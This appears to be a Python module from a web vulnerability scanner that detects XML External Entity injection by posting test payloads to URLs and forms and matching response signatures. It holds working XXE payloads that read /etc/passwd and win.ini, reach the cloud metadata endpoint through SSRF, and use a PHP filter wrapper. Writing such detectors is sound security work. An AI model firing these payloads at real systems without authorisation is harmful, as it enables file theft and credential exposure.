"""
Module: xxe - XML External Entity Injection detection
"""

from urllib.parse import urlparse, parse_qs
from bs4 import BeautifulSoup

XXE_PAYLOADS = [
    # Basic file read
    """<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><data>&xxe;</data></root>""",

    # Windows path
    """<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>
<root><data>&xxe;</data></root>""",

    # SSRF via XXE
    """<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<root><data>&xxe;</data></root>""",

    # Billion laughs DoS (safe version — just 2 levels)
    """<?xml version="1.0"?>
<!DOCTYPE lol [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;">
]>
<root><data>&lol2;</data></root>""",

    # PHP wrapper
    """<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]>
<root><data>&xxe;</data></root>""",
]

XXE_SIGNATURES = [
    "root:x:0:0",         # /etc/passwd
    "daemon:x:",
    "[extensions]",        # win.ini
    "ami-id",              # AWS metadata
    "instance-id",
]

XML_CONTENT_TYPES = [
    "application/xml",
    "text/xml",
    "application/soap+xml",
    "application/xhtml+xml",
]


def _is_xml_endpoint(url, resp):
    ct = resp.get("content_type", "").lower()
    return any(x in ct for x in XML_CONTENT_TYPES)


def _find_xml_forms(html, base_url):
    """Find forms that might accept XML data"""
    from urllib.parse import urljoin
    soup = BeautifulSoup(html, "html.parser")
    candidates = []
    for form in soup.find_all("form"):
        action = urljoin(base_url, form.get("action", base_url))
        method = form.get("method", "get").upper()
        enc = form.get("enctype", "")
        if "xml" in enc.lower() or method == "POST":
            candidates.append({"action": action, "method": method})
    return candidates


def run(urls, config, requester, logger):
    findings = []
    tested = set()

    xml_headers = {"Content-Type": "application/xml"}

    for url in urls:
        if url in tested:
            continue

        # Check if endpoint accepts XML
        resp = requester.get(url)
        if not resp:
            continue

        # Test POST endpoints that accept XML
        for payload in XXE_PAYLOADS:
            key = f"{url}:xxe"
            if key in tested:
                continue

            test_resp = requester.post(url, data=payload, headers=xml_headers)
            if not test_resp:
                continue

            body = test_resp["text"]
            for sig in XXE_SIGNATURES:
                if sig.lower() in body.lower():
                    tested.add(key)
                    findings.append({
                        "module": "xxe",
                        "severity": "Critical",
                        "url": url,
                        "title": "XXE: External Entity Injection",
                        "description": "Server processed an XML external entity. File read or SSRF may be possible.",
                        "evidence": f"Signature '{sig}' found in response body",
                    })
                    break

            # Look for error-based XXE clues
            error_clues = ["failed to open stream", "no such file", "syntax error", "xml parsing error"]
            for clue in error_clues:
                if clue in body.lower() and "xxe" not in str(tested):
                    findings.append({
                        "module": "xxe",
                        "severity": "Medium",
                        "url": url,
                        "title": "XXE: XML Parser Error (Possible XXE Entry Point)",
                        "description": "Server returned XML parser error — may process external entities.",
                        "evidence": f"Error clue: '{clue}' in response",
                    })
                    tested.add(key)
                    break

        # Try HTML forms
        if "text/html" in resp.get("content_type", ""):
            forms = _find_xml_forms(resp["text"], url)
            for form in forms:
                key = f"{form['action']}:xxe_form"
                if key in tested:
                    continue
                for payload in XXE_PAYLOADS[:2]:
                    r = requester.post(form["action"], data=payload, headers=xml_headers)
                    if not r:
                        continue
                    for sig in XXE_SIGNATURES:
                        if sig.lower() in r["text"].lower():
                            tested.add(key)
                            findings.append({
                                "module": "xxe",
                                "severity": "Critical",
                                "url": form["action"],
                                "title": "XXE via Form: External Entity Injection",
                                "description": "Form endpoint processed XML external entity.",
                                "evidence": f"Signature: '{sig}'",
                            })
                            break

    return findings
